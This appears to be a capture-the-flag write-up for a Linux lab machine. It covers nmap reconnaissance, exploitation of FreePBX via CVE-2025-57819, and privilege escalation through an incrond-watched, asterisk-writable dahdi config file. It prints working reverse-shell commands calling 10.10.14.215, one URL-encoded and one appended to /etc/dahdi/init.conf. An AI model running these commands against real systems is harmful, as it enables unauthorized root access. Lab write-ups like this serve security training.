# Connected

#### Difficulty: Easy | OS: Linux

## Information Gathering

First thing we do when approaching a new machine is a port scanning with `nmap` to see what services are exposed:

![nmap](images/nmap.png)

From this scan we see that we have `SSH` on port 22 and a web server on port 80; let's go check the web server on port 80:

![web1](images/web1.png)

We are presented to the `FreePBX` administration page; at the bottom of the page, we can see the version running which is `16.0.40.7`; let's see if is there any known vulnerability since there's nothing else we can to on the web page.

After some research, we discover that it is affected by `CVE-2025-57819`, which allows unauthenticated RCE.

## Exploitation

After getting a Proof of Concept, we can run the exploit to get a reverse shell:

![poc](images/poc.png)

This exploit created a web shell; let's use it to get a complete reverse shell by using a URL encode to our command:

```bash
%2Fbin%2Fbash%20-i%20%3E%26%20%2Fdev%2Ftcp%2F10.10.14.215%2F6666%200%3E%261
```

![user](images/user.png)

## Information Gathering

Now that we have user access to the machine, we can start an information gathering process to get root privileges.

Since the previous CVE used cronjobs, let's look if there are any running in the system:

![cronl](images/cronl.png)

We see that `/usr/sbin/incrond` is running as root; let's search for more info:

```bash
grep -R "IN_CREATE\|IN_MODIFY\|IN_CLOSE_WRITE" / 2>/dev/null
```

We get this key findings:

- incrond (running as root) watches `/var/spool/asterisk/sysadmin/dahdi_restart` for `IN_CLOSE_WRITE` and runs `/usr/sbin/sysadmin_dahdi_restart`
- `sysadmin_dahdi_restart` calls `/etc/init.d/dahdi restart` as root
- `/etc/init.d/dahdi` sources `/etc/dadhdi/init.conf` at line 69 as root
- `/etc/dahdi/init.conf` is owned and writable by `asterisk`


## Privilege Escalation

Let's append reverse shell payload to init.conf:

```bash
echo 'bash -i >& /dev/tcp/10.10.14.215/6666 0>&1' >> /etc/dahdi/init.conf
```

Let's trigger the incrond by writing to dahdi_restart:

```bash
echo "1" > /var/spool/asterisk/sysadmin/dahdi_restart
```




